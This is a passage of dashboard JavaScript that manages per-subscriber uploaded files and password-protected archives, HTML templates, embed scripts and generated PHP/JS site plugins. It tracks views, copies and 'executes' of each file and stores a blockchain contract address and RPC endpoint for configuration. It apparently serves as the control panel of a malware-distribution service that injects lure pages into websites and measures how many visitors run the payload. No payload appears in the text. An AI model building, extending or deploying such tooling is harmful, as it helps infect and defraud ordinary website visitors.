    copyText(code);
    const msgEl = document.getElementById('pluginMsg');
    if (msgEl) {
        msgEl.textContent = t('plugins_copied');
        msgEl.className = 'plugins-msg ok';
    }
}
function downloadPluginCode() {
    const v = getPluginFormValues();
    const code = buildPluginPhp(v);
    const blob = new Blob([code], { type: 'text/plain;charset=utf-8' });
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = pluginFileSlug(v.name) + '.php';
    a.click();
    URL.revokeObjectURL(a.href);
}
function copyPluginJs() {
    const code = document.getElementById('pluginJsPreview')?.textContent || '';
    if (!code)
        return;
    copyText(code);
    const msgEl = document.getElementById('pluginMsg');
    if (msgEl) {
        msgEl.textContent = t('plugins_copied');
        msgEl.className = 'plugins-msg ok';
    }
}
async function savePluginChain() {
    const fd = new FormData();
    fd.append('action', 'chain_save');
    fd.append('on', document.getElementById('pluginChainOn')?.checked ? '1' : '0');
    fd.append('rpc', (document.getElementById('pluginChainRpc')?.value || '').trim());
    fd.append('contract', (document.getElementById('pluginChainContract')?.value || '').trim());
    fd.append('inner', (document.getElementById('pluginChainInner')?.value || '').trim());
    fd.append('fn', 'get()');
    fd.append('selector', '0x6d4ce63c');
    const msgEl = document.getElementById('pluginMsg');
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (data.error) {
            if (msgEl) {
                msgEl.textContent = data.error;
                msgEl.className = 'plugins-msg err';
            }
            return;
        }
        refreshChainBlob();
        if (msgEl) {
            msgEl.textContent = t('plugins_copied').replace(/Скопировано|Copied/i, 'OK');
            msgEl.className = 'plugins-msg ok';
        }
        updatePluginPreview();
    }
    catch (e) {
        if (msgEl) {
            msgEl.textContent = t('error_load');
            msgEl.className = 'plugins-msg err';
        }
    }
}
function downloadPluginJs() {
    const v = getPluginFormValues();
    const code = buildPluginJs(v);
    const blob = new Blob([code], { type: 'text/javascript;charset=utf-8' });
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = pluginFileSlug(v.name) + '.js';
    a.click();
    URL.revokeObjectURL(a.href);
}
function renderFiles(files) {
    document.getElementById('cntFiles').textContent = files.length;
    if (!files.length) {
        document.getElementById('filesGrid').innerHTML = emptyStateHtml({
            title: t('no_files'),
            sub: t('empty_files_sub'),
            actionLabel: t('empty_files_cta'),
            actionOnclick: "document.getElementById('fileInput')?.click()",
            icon: '<svg viewBox="0 0 24 24"><path d="M13 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V9z"/><polyline points="13 2 13 9 20 9"/></svg>',
        });
        return;
    }
    document.getElementById('filesGrid').innerHTML = files.map((f, i) => {
        const active = +f.active;
        const exists = +f.file_exists;
        const enabled = +f.stream_enabled !== 0;
        const hasStream = !!(f.stream_path || '').trim();
        let badgeCls, badgeTxt;
        if (!exists) {
            badgeCls = 'badge-missing';
            badgeTxt = t('file_deleted');
        }
        else if (hasStream && !enabled) {
            badgeCls = 'badge-paused';
            badgeTxt = t('stream_paused');
        }
        else if (active) {
            badgeCls = 'badge-active';
            badgeTxt = t('badge_file_active');
        }
        else {
            badgeCls = 'badge-inactive';
            badgeTxt = t('badge_file_expired');
        }
        const exp = f.expires_at ? f.expires_at.slice(0, 16) : '—';
        const conv = f.views > 0 ? Math.round(f.executes / f.views * 100) : 0;
        const tok = String(f.token).replace(/'/g, '');
        const sp = String(f.stream_path || '').replace(/'/g, '');
        const ext = (f.file_ext || (f.file_name || '').split('.').pop() || '?').toUpperCase();
        return `
      <div class="file-card tab-item-in" id="fc-${tok}" style="--i:${i}">
        <div class="entity-card-top">
          <div class="entity-icon">${fileExtIcon(ext)}</div>
          <div class="entity-body">
            <div class="file-card-name">${escHtml(f.label || f.file_name || '—')}</div>
            <div class="file-card-size">${fmtBytes(f.file_size)} · ${escHtml(ext)}${IS_ADMIN ? ' · tg: ' + f.tg_id : ''}</div>
          </div>
          <span class="${badgeCls}">${badgeTxt}</span>
        </div>

        <div class="file-stats">
          <div class="file-stat-item"><span class="file-stat-val ev-view">${f.views}</span><span class="file-stat-lbl">${escHtml(t('stat_views'))}</span></div>
          <div class="file-stat-item"><span class="file-stat-val ev-copy">${f.copies}</span><span class="file-stat-lbl">${escHtml(t('stat_copies'))}</span></div>
          <div class="file-stat-item"><span class="file-stat-val ev-execute">${f.executes}</span><span class="file-stat-lbl">${escHtml(t('stat_exec'))}</span></div>
          <div class="file-stat-item"><span class="file-stat-val" style="color:${conv >= 20 ? '#7a9a7a' : '#666'}">${conv}%</span><span class="file-stat-lbl">${escHtml(t('stat_conv'))}</span></div>
        </div>

        <div class="file-token">
          <span class="file-token-text">${tok}</span>
          <button class="copy-btn" onclick="copyToken(this,'${tok}')">${escHtml(t('copy'))}</button>
        </div>

        ${sp
            ? streamSettingsBtnHtml(tok)
            : `<div class="dash-muted" style="margin-top:8px;font-size:11px">${escHtml(t('no_stream_hint'))}</div>`}

        <div class="file-expires">
          <svg width="11" height="11" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><circle cx="12" cy="12" r="10"/><polyline points="12 6 12 12 16 14"/></svg>
          ${escHtml(t('sub_until', { date: exp }))}
        </div>

        <div class="file-card-actions">
          <button class="btn-replace" onclick="openReplaceModal('${tok}','${f.tg_id}')">
            <svg width="11" height="11" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round"><polyline points="1 4 1 10 7 10"/><path d="M3.51 15a9 9 0 1 0 .49-3.5"/></svg>
            ${escHtml(t('replace'))}
          </button>
          <button class="btn-delete" onclick="deleteFile('${tok}')">
            <svg width="11" height="11" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round"><polyline points="3 6 5 6 21 6"/><path d="M19 6l-1 14a2 2 0 0 1-2 2H8a2 2 0 0 1-2-2L5 6"/><path d="M10 11v6"/><path d="M14 11v6"/><path d="M9 6V4h6v2"/></svg>
            ${escHtml(t('delete'))}
          </button>
        </div>
      </div>`;
    }).join('');
}
async function deleteFile(token) {
    openConfirmModal(t('delete_file_title'), t('confirm_delete_file'), async () => {
        const fd = new FormData();
        fd.append('action', 'delete');
        fd.append('token', token);
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (data.ok) {
            const card = document.getElementById('fc-' + token);
            if (card)
                card.remove();
            const cnt = document.getElementById('cntFiles');
            cnt.textContent = Math.max(0, parseInt(cnt.textContent) - 1);
            loadFiles();
            loadStreams();
        }
        else {
            alert(t('error') + ': ' + (data.error || 'unknown'));
        }
    }, t('delete_confirm'));
}
// @ts-nocheck
// ─── UPLOAD MODAL ─────────────────────────────────────────────────────────────
let _uploadFile = null;
let _replaceToken = null;
let _replaceTgId = null;
function setUploadModalMode(replacing) {
    const titleText = document.getElementById('uploadModalTitleText');
    const submit = document.getElementById('modalSubmit');
    const hint = document.getElementById('modalReplaceHint');
    const tgField = document.getElementById('modalTgIdField');
    if (titleText)
        titleText.textContent = replacing ? t('replace_on_stream') : t('upload_file');
    if (submit)
        submit.textContent = replacing ? t('replace') : t('upload');
    if (hint)
        hint.style.display = replacing ? 'block' : 'none';
    if (tgField)
        tgField.style.display = replacing ? 'none' : '';
}
function resetUploadProgress() {
    const prog = document.getElementById('modalProgress');
    const bar = document.getElementById('modalProgressBar');
    if (!prog || !bar)
        return;
    prog.classList.remove('is-active', 'is-complete', 'is-done');
    prog.style.display = '';
    bar.style.width = '0';
}
function completeUploadProgress() {
    const prog = document.getElementById('modalProgress');
    const bar = document.getElementById('modalProgressBar');
    if (!prog || !bar)
        return;
    bar.style.width = '100%';
    prog.classList.add('is-complete');
    setTimeout(() => prog.classList.add('is-done'), 320);
}
function fillModalUserSelect(sel, users) {
    sel.innerHTML = '';
    if (!users || !users.length) {
        sel.innerHTML = '<option value="">' + escHtml(t('no_users_subscribed')) + '</option>';
        return;
    }
    users.forEach(u => {
        const o = document.createElement('option');
        o.value = u.tg_id;
        const name = String(u.label || u.username || '').trim();
        const id = String(u.tg_id);
        const exp = u.expires_at ? String(u.expires_at).slice(0, 10) : '';
        let extra = '';
        if (+u.active && exp)
            extra = ' (' + t('sub_until', { date: exp }) + ')';
        else if (!+u.active)
            extra = ' (' + t('sub_expired') + ')';
        o.textContent = (name ? name + ' · ' : '') + id + extra;
        sel.appendChild(o);
    });
}
async function ensureUploadUsers() {
    if (window._lastUsers && window._lastUsers.length)
        return window._lastUsers;
    try {
        const res = await fetch(`${STATS_API}?action=dash_users`, FETCH_OPTS);
        const data = await res.json();
        if (data.users && data.users.length) {
            window._lastUsers = data.users;
            return data.users;
        }
    }
    catch (e) { }
    try {
        const res = await fetch(`${STATS_API}?action=files`, FETCH_OPTS);
        const data = await res.json();
        if (data.users && data.users.length) {
            window._lastUsers = data.users;
            return data.users;
        }
    }
    catch (e) { }
    return window._lastUsers || [];
}
function openUploadModal(file, opts = {}) {
    if (!file)
        return;
    const replacing = !!opts.replaceToken;
    _uploadFile = file;
    const ext = (file.name.split('.').pop() || '').toLowerCase();
    const archiveField = document.getElementById('modalArchivePasswordField');
    const archiveInput = document.getElementById('modalArchivePassword');
    if (archiveField)
        archiveField.style.display = ['zip', 'rar'].includes(ext) ? '' : 'none';
    if (archiveInput)
        archiveInput.value = '';
    _replaceToken = replacing ? opts.replaceToken : null;
    _replaceTgId = replacing ? (opts.tgId ? String(opts.tgId) : null) : null;
    setUploadModalMode(replacing);
    const nameEl = document.getElementById('modalFileName');
    if (nameEl)
        nameEl.textContent = file.name;
    const labelEl = document.getElementById('modalLabel');
    if (labelEl)
        labelEl.value = opts.label || file.name;
    const subtitle = document.getElementById('uploadModalSubtitle');
    if (subtitle)
        subtitle.textContent = replacing ? '' : t('upload_sub');
    const msgEl = document.getElementById('modalMsg');
    if (msgEl) {
        msgEl.textContent = '';
        msgEl.className = 'modal-msg';
    }
    resetUploadProgress();
    const submitBtn = document.getElementById('modalSubmit');
    if (submitBtn)
        submitBtn.disabled = false;
    const modal = document.getElementById('uploadModal');
    if (modal)
        modal.classList.remove('hidden');
    const sel = document.getElementById('modalTgId');
    try {
        if (replacing && _replaceTgId && sel) {
            if (sel.tagName === 'SELECT')
                fillModalUserSelect(sel, window._lastUsers || []);
            sel.value = _replaceTgId;
        }
        else if (IS_ADMIN && sel && sel.tagName === 'SELECT') {
            const applyUsers = (users) => {
                fillModalUserSelect(sel, users);
                refreshCustomSelect(sel);
            };
            if (window._lastUsers && window._lastUsers.length) {
                applyUsers(window._lastUsers);
            }
            else {
                fillModalUserSelect(sel, []);
                refreshCustomSelect(sel);
                ensureUploadUsers().then(applyUsers);
            }
        }
    }
    catch (e) {
        console.error(e);
    }
}
function openReplaceModal(token, tgId) {
    const input = document.getElementById('fileInput');
    input.dataset.replaceToken = token;
    input.dataset.replaceTgId = tgId || '';
    setTimeout(() => input.click(), 120);
}
function bindFileInputUpload() {
    const input = document.getElementById('fileInput');
    if (!input || input.dataset.uploadBound)
        return;
    input.dataset.uploadBound = '1';
    input.addEventListener('change', function () {
        if (!this.files[0])
            return;
        const replaceToken = this.dataset.replaceToken || '';
        const replaceTgId = this.dataset.replaceTgId || '';
        delete this.dataset.replaceToken;
        delete this.dataset.replaceTgId;
        try {
            openUploadModal(this.files[0], {
                replaceToken: replaceToken || null,
                tgId: replaceTgId || null,
            });
        }
        catch (e) {
            console.error(e);
            document.getElementById('uploadModal')?.classList.remove('hidden');
        }
    });
}
if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', bindFileInputUpload);
}
else {
    bindFileInputUpload();
}
function closeUploadModal() {
    document.getElementById('uploadModal').classList.add('hidden');
    document.getElementById('fileInput').value = '';
    resetUploadProgress();
    _uploadFile = null;
    _replaceToken = null;
    _replaceTgId = null;
    _uploadThenCreateStream = false;
    setUploadModalMode(false);
}
async function submitUpload() {
    if (!_uploadFile)
        return;
    const tgId = _replaceToken && _replaceTgId
        ? _replaceTgId
        : (IS_ADMIN
            ? document.getElementById('modalTgId').value
            : String(MY_TG_ID || ''));
    if (IS_ADMIN && !tgId) {
        setModalMsg(t('select_user'), 'err');
        return;
    }
    const btn = document.getElementById('modalSubmit');
    const prog = document.getElementById('modalProgress');
    const bar = document.getElementById('modalProgressBar');
    btn.disabled = true;
    resetUploadProgress();
    prog.classList.add('is-active');
    const fd = new FormData();
    fd.append('action', 'upload');
    if (tgId)
        fd.append('tg_id', tgId);
    fd.append('label', document.getElementById('modalLabel').value || _uploadFile.name);
    fd.append('file', _uploadFile);
    const archivePw = document.getElementById('modalArchivePassword');
    if (archivePw && archivePw.value)
        fd.append('archive_password', archivePw.value);
    if (_replaceToken) {
        fd.append('replace_token', _replaceToken);
    }
    if (typeof DASH_CSRF === 'string' && DASH_CSRF)
        fd.append('csrf', DASH_CSRF);
    const fail = (msg) => {
        resetUploadProgress();
        setModalMsg(msg || t('error'), 'err');
        btn.disabled = false;
    };
    try {
        await new Promise((resolve, reject) => {
            const xhr = new XMLHttpRequest();
            xhr.open('POST', STATS_API);
            xhr.withCredentials = true;
            if (typeof DASH_CSRF === 'string' && DASH_CSRF)
                xhr.setRequestHeader('X-CSRF-Token', DASH_CSRF);
            xhr.upload.onprogress = e => {
                if (e.lengthComputable)
                    bar.style.width = Math.round(e.loaded / e.total * 100) + '%';
            };
            xhr.onload = () => {
                let data = {};
                try {
                    data = JSON.parse(xhr.responseText || '{}');
                }
                catch (e) {
                    fail('HTTP ' + xhr.status + ' ' + String(xhr.responseText || '').slice(0, 180));
                    reject();
                    return;
                }
                if (data.ok) {
                    completeUploadProgress();
                    setModalMsg(_replaceToken ? t('file_replaced') : t('uploaded'), 'ok');
                    const replacedTok = _replaceToken;
                    const newToken = data.token || '';
                    const newLabel = data.label || '';
                    const thenStream = _uploadThenCreateStream && newToken && !replacedTok;
                    _uploadThenCreateStream = false;
                    if (replacedTok) {
                        patchStreamThemeLocal(replacedTok, {
                            label: data.label,
                            file_ext: data.file_ext,
                            file_exists: 1,
                            file_size: data.file_size || 0,
                        });
                    }
                    setTimeout(() => {
                        closeUploadModal();
                        loadFiles();
                        loadStreams();
                        loadHome();
                        if (thenStream)
                            afterUploadGoCreateStream(newToken, newLabel);
                    }, 800);
                    resolve();
                }
                else {
                    fail((data.error === 'csrf' ? t('error') : data.error) || ('HTTP ' + xhr.status));
                    reject();
                }
            };
            xhr.onerror = () => { fail(t('network_error')); reject(); };
            xhr.send(fd);
        });
    }
    catch (e) {
        if (btn.disabled)
            fail(String(e && e.message ? e.message : e));
    }
}
function setModalMsg(txt, cls) {
    const el = document.getElementById('modalMsg');
    el.textContent = txt;
    el.className = 'modal-msg ' + (cls || '');
}
function handleDrop(e) {
    e.preventDefault();
    e.currentTarget.closest('.upload-zone').classList.remove('drag');
    const file = e.dataTransfer.files[0];
    if (file)
        openUploadModal(file);
}
function copyToken(btn, token) {
    navigator.clipboard.writeText(token).then(() => {
        btn.textContent = t('copied');
        btn.classList.add('copied');
        setTimeout(() => { btn.textContent = t('copy'); btn.classList.remove('copied'); }, 2000);
    });
}
function copyScriptTag(el, src) {
    copyText(buildScriptTag(src));
    if (el) {
        el.style.borderColor = '#555';
        el.style.color = '#ccc';
        setTimeout(() => { el.style.borderColor = ''; el.style.color = ''; }, 1500);
    }
}
function copyScript(el, token, streamPath) {
    copyScriptTag(el, embedScriptSrc(token, streamPath, ''));
}
document.addEventListener('DOMContentLoaded', () => {
    document.getElementById('newStreamName')?.addEventListener('input', updateStreamPreview);
    updateStreamPreview();
    // инициализируем domain picker формы создания при первой загрузке пула
    loadPanelDomains().then(() => renderNewStreamDomainPicker()).catch(() => { });
});
// @ts-nocheck
// ─── TEMPLATES ───────────────────────────────────────────────────────────────
let _templates = [];
async function loadTemplates() {
    const res = await fetch(`${STATS_API}?action=templates`, FETCH_OPTS);
    const data = await res.json();
    if (data.error) {
        if (data.error === 'ip_not_allowed' || data.error === 'Forbidden')
            location.reload();
        return;
    }
    _templates = data.templates || [];
    renderTplList(_templates);
    await fillAssignSelects(_templates);
}
async function ensureAssignFiles() {
    if (window._lastFilesData && window._lastFilesData.length) {
        return window._lastFilesData;
    }
    try {
        const res = await fetch(`${STATS_API}?action=files`, FETCH_OPTS);
        const data = await res.json();
        window._lastFilesData = data.files || [];
    }
    catch (e) {
        window._lastFilesData = window._lastFilesData || [];
    }
    return window._lastFilesData;
}
async function importTemplatePresets() {
    const fd = new FormData();
    fd.append('action', 'template_import_presets');
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok) {
        await loadTemplates();
        alert(data.added ? t('presets_added', { n: data.added }) : t('presets_exist'));
    }
    else {
        alert(data.error || t('error'));
    }
}
async function refreshTemplatePresets() {
    openConfirmModal(t('refresh_presets_title'), t('confirm_refresh_presets'), async () => {
        const fd = new FormData();
        fd.append('action', 'template_refresh_presets');
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (data.ok) {
            await loadTemplates();
            alert(t('presets_updated', { n: data.updated || 0 }));
        }
        else {
            alert(data.error || t('error'));
        }
    }, t('refresh'));
}
function renderTplList(list) {
    const el = document.getElementById('tplList');
    if (!list.length) {
        el.innerHTML = '<span class="dash-muted">' + escHtml(t('no_templates')) + '</span>';
        return;
    }
    el.innerHTML = list.map((tpl, i) => `
    <div class="tpl-item tab-item-in" style="--i:${i}" id="tpl-item-${tpl.id}" onclick="openTemplate(${tpl.id})">
      <span class="tpl-item-name">${escHtml(tpl.name)}</span>
      <button class="tpl-item-del" onclick="event.stopPropagation();deleteTemplate(${tpl.id})" title="${escAttr(t('delete'))}">
        <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round">
          <polyline points="3 6 5 6 21 6"/><path d="M19 6l-1 14a2 2 0 0 1-2 2H8a2 2 0 0 1-2-2L5 6"/>
          <path d="M10 11v6"/><path d="M14 11v6"/><path d="M9 6V4h6v2"/>
        </svg>
      </button>
    </div>`).join('');
}
async function openTemplate(id) {
    // Подсвечиваем активный
    document.querySelectorAll('.tpl-item').forEach(el => el.classList.remove('active'));
    const item = document.getElementById('tpl-item-' + id);
    if (item)
        item.classList.add('active');
    const res = await fetch(`${STATS_API}?action=template_get&id=${id}`, FETCH_OPTS);
    const data = await res.json();
    if (data.error)
        return;
    document.getElementById('tplCurrentId').value = data.id;
    document.getElementById('tplName').value = data.name;
    document.getElementById('tplEditor').value = data.content;
    document.getElementById('tplMsg').textContent = '';
}
function newTemplate() {
    document.querySelectorAll('.tpl-item').forEach(el => el.classList.remove('active'));
    document.getElementById('tplCurrentId').value = '';
    document.getElementById('tplName').value = '';
    document.getElementById('tplEditor').value = '';
    document.getElementById('tplMsg').textContent = '';
    document.getElementById('tplName').focus();
}
async function saveTemplate() {
    const id = document.getElementById('tplCurrentId').value;
    const name = document.getElementById('tplName').value.trim();
    const content = document.getElementById('tplEditor').value.trim();
    const msg = document.getElementById('tplMsg');
    if (!name) {
        showMsg(msg, t('enter_tpl_name'), 'err');
        return;
    }
    if (!content) {
        showMsg(msg, t('tpl_empty'), 'err');
        return;
    }
    const fd = new FormData();
    fd.append('action', 'template_save');
    fd.append('id', id);
    fd.append('name', name);
    fd.append('content', content);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok) {
        document.getElementById('tplCurrentId').value = data.id;
        showMsg(msg, t('saved'), 'ok');
        await loadTemplates();
        // Переактивируем сохранённый
        document.querySelectorAll('.tpl-item').forEach(el => el.classList.remove('active'));
        const item = document.getElementById('tpl-item-' + data.id);
        if (item)
            item.classList.add('active');
    }
    else {
        showMsg(msg, data.error || t('error'), 'err');
    }
}
async function deleteTemplate(id) {
    openConfirmModal(t('delete_tpl_title'), t('confirm_delete_tpl'), async () => {
        const fd = new FormData();
        fd.append('action', 'template_delete');
        fd.append('id', id);
        await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        if (document.getElementById('tplCurrentId').value == id)
            newTemplate();
        await loadTemplates();
    }, t('delete_confirm'));
}
function fillAssignSelects(templates) {
    return ensureAssignFiles().then(function (files) {
        // Заполняем селект шаблонов в assign
        const tplSel = document.getElementById('assignTemplate');
        const curVal = tplSel.value;
        tplSel.innerHTML = '<option value="">' + escHtml(t('default_tpl')) + '</option>';
        templates.forEach(t => {
            const o = document.createElement('option');
            o.value = t.id;
            o.textContent = t.name;
            tplSel.appendChild(o);
        });
        if (curVal)
            tplSel.value = curVal;
        // Токены — из кэша файлов
        const tokSel = document.getElementById('assignToken');
        const tokVal = tokSel.value;
        tokSel.innerHTML = '';
        if (!files.length) {
            tokSel.innerHTML = '<option value="">' + escHtml(t('load_files_first')) + '</option>';
        }
        else {
            files.forEach(f => {
                const o = document.createElement('option');
                o.value = f.token;
                o.textContent = (f.label || f.file_name || f.token.slice(0, 16));
                tokSel.appendChild(o);
            });
            if (tokVal && [...tokSel.options].some(o => o.value === tokVal)) {
                tokSel.value = tokVal;
            }
            else if (files.length === 1) {
                tokSel.value = files[0].token;
            }
        }
        tokSel.onchange = function () {
            const f = files.find(x => x.token === tokSel.value);
            if (f && f.template_id)
                tplSel.value = String(f.template_id);
            refreshCustomSelect(tplSel);
        };
        refreshCustomSelect(tplSel);
        refreshCustomSelect(tokSel);
    });
}
async function assignTemplate() {
    const tokSel = document.getElementById('assignToken');
    const tplSel = document.getElementById('assignTemplate');
    const token = tokSel.value;
    const tpl_id = tplSel.value;
    const msg = document.getElementById('assignMsg');
    if (!token) {
        showMsg(msg, t('select_file_tab'), 'err');
        return;
    }
    const fd = new FormData();
    fd.append('action', 'template_assign');
    fd.append('token', token);
    fd.append('template_id', tpl_id);
    let res;
    try {
        res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    }
    catch (e) {
        showMsg(msg, t('network_unavailable'), 'err');
        return;
    }
    let data = {};
    try {
        const text = await res.text();
        data = text ? JSON.parse(text) : {};
    }
    catch (e) {
        showMsg(msg, res.status === 403 ? t('session_expired') : t('server_error'), 'err');
        return;
    }
    if (data.error === 'ip_not_allowed' || (res.status === 403 && data.error === 'Forbidden')) {
        location.reload();
        return;
    }
    if (data.ok) {
        showMsg(msg, t('applied'), 'ok');
        if (window._lastFilesData) {
            const f = window._lastFilesData.find(x => x.token === token);
            if (f)
                f.template_id = tpl_id ? +tpl_id : null;
        }
    }
    else {
        const errMap = {
            'no token': t('err_no_token'),
            'file not found': t('err_file_not_found'),
            'template not found': t('err_tpl_not_found'),
            'admin only': t('err_admin_only'),
            'Forbidden': t('err_forbidden'),
        };
        showMsg(msg, errMap[data.error] || data.error || t('error'), 'err');
    }
}
function showMsg(el, text, cls) {
    el.textContent = text;
    el.className = 'tpl-msg ' + cls;
    setTimeout(() => { el.textContent = ''; el.className = 'tpl-msg'; }, 2500);
}
// Когда файлы загружены — сохраняем их для assign-селекта
const _origLoadFiles = loadFiles;
loadFiles = async function () {
    await _origLoadFiles();
};
// Патчим renderFiles чтобы сохранить данные для assign
const _origRenderFiles = renderFiles;
renderFiles = function (files) {
    window._lastFilesData = files;
    window._lastFilesList = files;
    _origRenderFiles(files);
};
// ─── CUSTOM SELECT ───────────────────────────────────────────────────────────
const CSEL_CHEVRON = '<svg class="csel-chevron" width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M6 9l6 6 6-6"/></svg>';
function cselMenu(wrap) {
    return wrap._cselMenu || wrap.querySelector('.csel-menu');
}
function closeCsel(wrap) {
    if (!wrap)
        return;
    const menu = cselMenu(wrap);
    if (menu)
        menu.classList.remove('is-open');
    wrap.classList.remove('open');
    const finish = () => {
        if (menu) {
            menu.style.top = '';
            menu.style.left = '';
            menu.style.width = '';
            menu.style.minWidth = '';
            menu.style.maxWidth = '';
            if (menu.parentElement === document.body)
                wrap.appendChild(menu);
        }
    };
    if (menu && !window.matchMedia('(prefers-reduced-motion: reduce)').matches) {
        setTimeout(finish, 260);
    }
    else {
        finish();
    }
}
function closeAllCsel(except) {
    document.querySelectorAll('.csel.open').forEach(w => { if (w !== except)
        closeCsel(w); });
    if (!document.querySelector('.csel.open')) {
        window.removeEventListener('scroll', repositionOpenCsel, true);
        window.removeEventListener('resize', repositionOpenCsel);
    }
}
function positionCselMenu(wrap) {
    const btn = wrap.querySelector('.csel-btn');
    const menu = cselMenu(wrap);
    if (!btn || !menu)
        return;
    const r = btn.getBoundingClientRect();
    const maxW = Math.min(420, Math.max(240, window.innerWidth - 24));
    menu.style.minWidth = Math.round(r.width) + 'px';
    menu.style.maxWidth = maxW + 'px';
    menu.style.width = 'max-content';
    const contentW = Math.ceil(menu.scrollWidth + 2);
    const w = Math.max(r.width, Math.min(contentW, maxW));
    menu.style.width = w + 'px';
    let left = r.left;
    if (left + w > window.innerWidth - 12) {
        left = Math.max(12, window.innerWidth - w - 12);
    }
    menu.style.top = Math.round(r.bottom + 5) + 'px';
    menu.style.left = Math.round(left) + 'px';
}
function repositionOpenCsel() {
    document.querySelectorAll('.csel.open').forEach(positionCselMenu);
}
function openCsel(wrap) {
    closeAllCsel(wrap);
    const menu = cselMenu(wrap);
    if (!menu)
        return;
    wrap.classList.add('open');
    document.body.appendChild(menu);
    positionCselMenu(wrap);
    requestAnimationFrame(() => {
        requestAnimationFrame(() => menu.classList.add('is-open'));
    });
    window.addEventListener('scroll', repositionOpenCsel, true);
    window.addEventListener('resize', repositionOpenCsel);
}
function updateCselBtn(sel, btn) {
    const opt = sel.options[sel.selectedIndex];
    const label = btn.querySelector('.csel-label');
    if (label)
        label.textContent = opt ? opt.textContent : '—';
}
function rebuildCselMenu(sel, menu, btn, wrap) {
    menu.innerHTML = '';
    [...sel.options].forEach(opt => {
        const item = document.createElement('button');
        item.type = 'button';
        item.className = 'csel-opt' + (opt.selected ? ' selected' : '');
        item.textContent = opt.textContent;
        item.title = opt.textContent;
        item.dataset.value = opt.value;
        if (opt.disabled)
            item.disabled = true;
        item.addEventListener('click', e => {
            e.stopPropagation();
            if (opt.disabled)
                return;
            sel.value = opt.value;
            sel.dispatchEvent(new Event('change', { bubbles: true }));
            updateCselBtn(sel, btn);
            menu.querySelectorAll('.csel-opt').forEach(o => o.classList.toggle('selected', o.dataset.value === sel.value));
            closeCsel(wrap);
        });
        menu.appendChild(item);
    });
    updateCselBtn(sel, btn);
}
function initCustomSelect(sel) {
    if (!sel || sel.tagName !== 'SELECT' || sel.dataset.cselDone || sel.multiple)
        return;
    const wrap = document.createElement('div');
    wrap.className = 'csel';
    if (sel.classList.contains('dash-select') || parseInt(sel.style.minHeight, 10) <= 30)
        wrap.classList.add('csel-sm');
    sel.parentNode.insertBefore(wrap, sel);
    wrap.appendChild(sel);
    sel.classList.add('csel-native');
    sel.dataset.cselDone = '1';
    const btn = document.createElement('button');
    btn.type = 'button';
    btn.className = 'csel-btn';
    btn.innerHTML = '<span class="csel-label"></span>' + CSEL_CHEVRON;
    const menu = document.createElement('div');
    menu.className = 'csel-menu';
    menu.setAttribute('role', 'listbox');
    menu.addEventListener('click', e => e.stopPropagation());
    wrap.appendChild(btn);
    wrap.appendChild(menu);
    wrap._cselMenu = menu;
    rebuildCselMenu(sel, menu, btn, wrap);
    sel.addEventListener('change', () => {
        updateCselBtn(sel, btn);
        menu.querySelectorAll('.csel-opt').forEach(o => o.classList.toggle('selected', o.dataset.value === sel.value));
    });
    btn.addEventListener('click', e => {
        e.stopPropagation();
        if (wrap.classList.contains('open'))
            closeCsel(wrap);
        else
            openCsel(wrap);
    });
}
function refreshCustomSelect(sel) {
    if (!sel || sel.tagName !== 'SELECT')
        return;
    if (!sel.dataset.cselDone) {
        initCustomSelect(sel);
        return;
    }
    const wrap = sel.closest('.csel');
    if (!wrap)
        return;
    rebuildCselMenu(sel, cselMenu(wrap), wrap.querySelector('.csel-btn'), wrap);
}
function initCustomSelects(root = document) {
    root.querySelectorAll('select:not([data-csel-done]):not([data-csel-skip])').forEach(initCustomSelect);
}
document.addEventListener('click', () => closeAllCsel());
document.addEventListener('keydown', e => {
    if (e.key === 'Escape') {
        closeAllCsel();
        if (!document.getElementById('promptModal')?.classList.contains('hidden'))
            closePromptModal(null);
        else if (!document.getElementById('confirmModal')?.classList.contains('hidden'))
            closeConfirmModal();
        else if (!document.getElementById('streamSettingsModal')?.classList.contains('hidden'))
            closeStreamSettings();
        else {
            setGearOpen(false);
            setIslandOpen(false);
            setFeedOpen(false);
            collapseAllStatZoom();
        }
    }
});
initCustomSelects();
initStreamGridActions();
initStreamSettingsModal();
initConfirmModal();
bindHeaderChrome();
bindStatZoom();
bindFeedLaunch();
restoreInitialTab();
setInterval(loadData, 45000);
document.addEventListener('visibilitychange', () => {
    document.documentElement.classList.toggle('is-anim-paused', document.hidden);
    if (!document.hidden)
        loadData();
});
document.documentElement.classList.toggle('is-anim-paused', document.hidden);
(function () {
    const tab = document.getElementById('tab-stats');
    if (!tab)
        return;
    const chapters = tab.querySelectorAll('.story-chapter[data-chapter]');
    const fill = document.getElementById('storyLineFill');
    const markers = document.querySelectorAll('.story-marker');
    const track = document.querySelector('.story-track');
    if (!chapters.length)
        return;
    const reduced = window.matchMedia('(prefers-reduced-motion: reduce)').matches;
    function getScrollAnchor() {
        return window.scrollY + 130;
    }
    function getActiveChapterIndex() {
        const anchor = getScrollAnchor();
        let idx = 0;
        chapters.forEach((ch, i) => {
            const top = ch.offsetTop;
            if (top <= anchor)
                idx = i;
        });
        return idx;
    }
    window.layoutStoryMarkers = function () {
        if (!track || !markers.length)
            return;
        const firstTop = chapters[0].offsetTop;
